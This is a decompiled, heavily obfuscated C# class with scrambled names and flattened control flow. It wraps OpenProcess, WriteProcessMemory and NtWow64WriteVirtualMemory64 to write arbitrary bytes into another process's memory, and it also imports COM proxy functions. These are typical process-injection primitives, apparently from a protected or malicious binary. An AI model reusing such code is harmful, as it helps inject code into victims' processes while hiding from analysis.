using System;
using System.Runtime.InteropServices;
using iJGS0KSKPRob5vBdXYQ;
using kmDVaHMryI7Iud0MWO7;

namespace G4TnPAuk79kIsLGFcCi;

internal class vkjgJWuqxpPj7s0h33C
{
	private static vkjgJWuqxpPj7s0h33C x3cYNkjzZy8RVJttpaE;

	public static bool VgcuPVdTlD(IntPtr P_0, ulong P_1, byte[] P_2)
	{
		IntPtr intPtr = gorNyhYZOST9P9sjebp(P_2.Length);
		aQ9im9Yu3Nwwk8sv3Qx(P_2, 0, intPtr, P_2.Length);
		if (!Environment.Is64BitProcess)
		{
			goto IL_004d;
		}
		IntPtr intPtr2 = default(IntPtr);
		bool flag = tAJuwBnEH5(P_0, (IntPtr)(long)P_1, intPtr, Jltni7YiTqwjCIrnHvN(P_2.Length), out intPtr2);
		goto IL_0168;
		IL_0009:
		int num;
		ulong num3 = default(ulong);
		int num2 = default(int);
		while (true)
		{
			switch (num)
			{
			case 5:
				break;
			case 1:
				goto IL_004d;
			case 4:
				intPtr2 = (IntPtr)(long)num3;
				num = 0;
				if (_003CModule_003E_007B9a1473d4_002D8ea0_002D4929_002Db234_002D6fdf4b73fcd0_007D.m_f0975f283de5419296cdf056f28d40f6.m_a7ae1cef57e24e9d94d8494b0bc32582 == 0)
				{
					num = 2;
				}
				continue;
			case 3:
				num2 = ICauWjICrw(P_0, P_1, intPtr, (ulong)P_2.Length, ref num3);
				num = 6;
				continue;
			case 6:
				flag = num2 == 0;
				if (!flag)
				{
					num = 0;
					if (_003CModule_003E_007B9a1473d4_002D8ea0_002D4929_002Db234_002D6fdf4b73fcd0_007D.m_f0975f283de5419296cdf056f28d40f6.m_0da315849de54ed684f9b65d215cef82 != 0)
					{
						num = 0;
					}
					continue;
				}
				goto case 4;
			default:
				vdSuDkscW8((uint)num2);
				num = 4;
				continue;
			case 2:
				goto IL_0168;
			}
			break;
		}
		if (flag)
		{
			return intPtr2 == Jltni7YiTqwjCIrnHvN(P_2.Length);
		}
		return false;
		IL_0168:
		Marshal.FreeHGlobal(intPtr);
		num = 5;
		if (_003CModule_003E_007B9a1473d4_002D8ea0_002D4929_002Db234_002D6fdf4b73fcd0_007D.m_f0975f283de5419296cdf056f28d40f6.m_bce4b204c5eb439e85306ab3613964ca == 0)
		{
			num = 0;
		}
		goto IL_0009;
		IL_004d:
		num3 = 0uL;
		num = 3;
		if (_003CModule_003E_007B9a1473d4_002D8ea0_002D4929_002Db234_002D6fdf4b73fcd0_007D.m_f0975f283de5419296cdf056f28d40f6.m_bed5d4f0a03148a6a1267041c003d632 == 0)
		{
			num = 2;
		}
		goto IL_0009;
	}

	public static bool gj3uVlS2tV(IntPtr P_0, IntPtr P_1, byte[] P_2)
	{
		IntPtr intPtr = Marshal.AllocHGlobal(P_2.Length);
		aQ9im9Yu3Nwwk8sv3Qx(P_2, 0, intPtr, P_2.Length);
		int num = 0;
		if (_003CModule_003E_007B9a1473d4_002D8ea0_002D4929_002Db234_002D6fdf4b73fcd0_007D.m_f0975f283de5419296cdf056f28d40f6.m_535a40a082c54b57bf9d2884a82ecb7a != 0)
		{
			num = 0;
		}
		switch (num)
		{
		default:
		{
			IntPtr intPtr2;
			bool num2 = tAJuwBnEH5(P_0, P_1, intPtr, (IntPtr)P_2.Length, out intPtr2);
			Marshal.FreeHGlobal(intPtr);
			if (num2)
			{
				return intPtr2 == (IntPtr)P_2.Length;
			}
			return false;
		}
		}
	}

	public static IntPtr n07uehnBeV(int P_0)
	{
		uint num = 1024u;
		uint num2 = 8u;
		uint num3 = 32u;
		uint num4 = 16u;
		return g7ZuEPxd2N(2 | num | num2 | num3 | num4, _0020: false, (uint)P_0);
	}

	[DllImport("kernel32.dll", EntryPoint = "WriteProcessMemory", SetLastError = true)]
	public static extern bool tAJuwBnEH5(IntPtr P_0, IntPtr P_1, IntPtr P_2, IntPtr P_3, out IntPtr P_4);

	[DllImport("ntdll.dll", EntryPoint = "NtWow64WriteVirtualMemory64", SetLastError = true)]
	public static extern int ICauWjICrw(IntPtr P_0, ulong P_1, IntPtr P_2, ulong P_3, ref ulong P_4);

	[DllImport("kernel32.dll", EntryPoint = "SetLastError", SetLastError = true)]
	public static extern void vdSuDkscW8(uint P_0);

	[DllImport("kernel32.dll", EntryPoint = "CloseHandle", SetLastError = true)]
	public static extern bool GaLudWfBI0(IntPtr P_0);

	[DllImport("kernel32.dll", EntryPoint = "OpenProcess", SetLastError = true)]
	public static extern IntPtr g7ZuEPxd2N(uint P_0, bool P_1, uint P_2);

	[DllImport("ole32.dll", EntryPoint = "CoCreateInstance")]
	public static extern int DlGuCtlSPX(ref Guid P_0, IntPtr P_1, uint P_2, ref Guid P_3, out IntPtr P_4);

	[DllImport("ole32.dll", EntryPoint = "CoSetProxyBlanket")]
	public static extern int MNhuytxdZF(IntPtr P_0, uint P_1, uint P_2, IntPtr P_3, uint P_4, uint P_5, IntPtr P_6, uint P_7);

	[DllImport("oleaut32.dll", EntryPoint = "SysAllocStringByteLen")]
	public static extern IntPtr fRCuxlArka(byte[] P_0, uint P_1);

	[DllImport("oleaut32.dll", EntryPoint = "SysStringByteLen")]
	public static extern IntPtr bdruhnhkcN(IntPtr P_0);

	public vkjgJWuqxpPj7s0h33C()
	{
		jrtxoAM3Ka8sl6FpDcw.VABMchanGb();
		lDgvNTY8TrmJuL2uyq0();
		base._002Ector();
		int num = 0;
		if (_003CModule_003E_007B9a1473d4_002D8ea0_002D4929_002Db234_002D6fdf4b73fcd0_007D.m_f0975f283de5419296cdf056f28d40f6.m_6d42ef378ba34dae959fbb44b007a68f == 0)
		{
			num = 0;
		}
		switch (num)
		{
		case 0:
			break;
		}
	}

	internal static IntPtr gorNyhYZOST9P9sjebp(int P_0)
	{
		return Marshal.AllocHGlobal(P_0);
	}

	internal static void aQ9im9Yu3Nwwk8sv3Qx(object P_0, int P_1, IntPtr P_2, int P_3)
	{
		Marshal.Copy((byte[])P_0, P_1, P_2, P_3);
	}

	internal static IntPtr Jltni7YiTqwjCIrnHvN(int P_0)
	{
		return (IntPtr)P_0;
	}

	internal static bool eRXQZPYJyrs6xIJLRnO()
	{
		return x3cYNkjzZy8RVJttpaE == null;
	}

	internal static vkjgJWuqxpPj7s0h33C NoI7ZfYNIestutqfr2R()
	{
		return x3cYNkjzZy8RVJttpaE;
	}

	internal static void lDgvNTY8TrmJuL2uyq0()
	{
		XU91ICSMIUXLwtJ44QM.xR0PMLbeVc();
	}
}
